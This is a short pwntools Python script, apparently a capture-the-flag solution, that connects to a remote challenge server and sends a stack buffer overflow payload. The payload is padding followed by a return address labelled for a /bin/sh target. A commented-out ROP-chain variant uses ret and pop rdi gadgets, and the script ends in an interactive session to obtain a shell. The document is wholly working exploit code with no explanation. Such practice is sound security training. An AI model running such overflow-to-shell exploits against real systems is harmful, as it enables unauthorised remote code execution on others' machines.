from pwn import *

context(log_level = 'debug', arch = 'amd64', os = 'linux')
p = remote('node5.anna.nssctf.cn', '26567')

_ret = 0x40101a
_pop_rdi = 0x401303
_bin_sh = 0x401257
# 0x20 + 8
payload = flat(b'a' * (0x20 + 8), p64(_bin_sh))
# payload = flat(b'a' * (0x20 + 8), p64(_ret), p64(_pop_rdi), p64(_bin_sh))

p.sendline(payload)
p.interactive()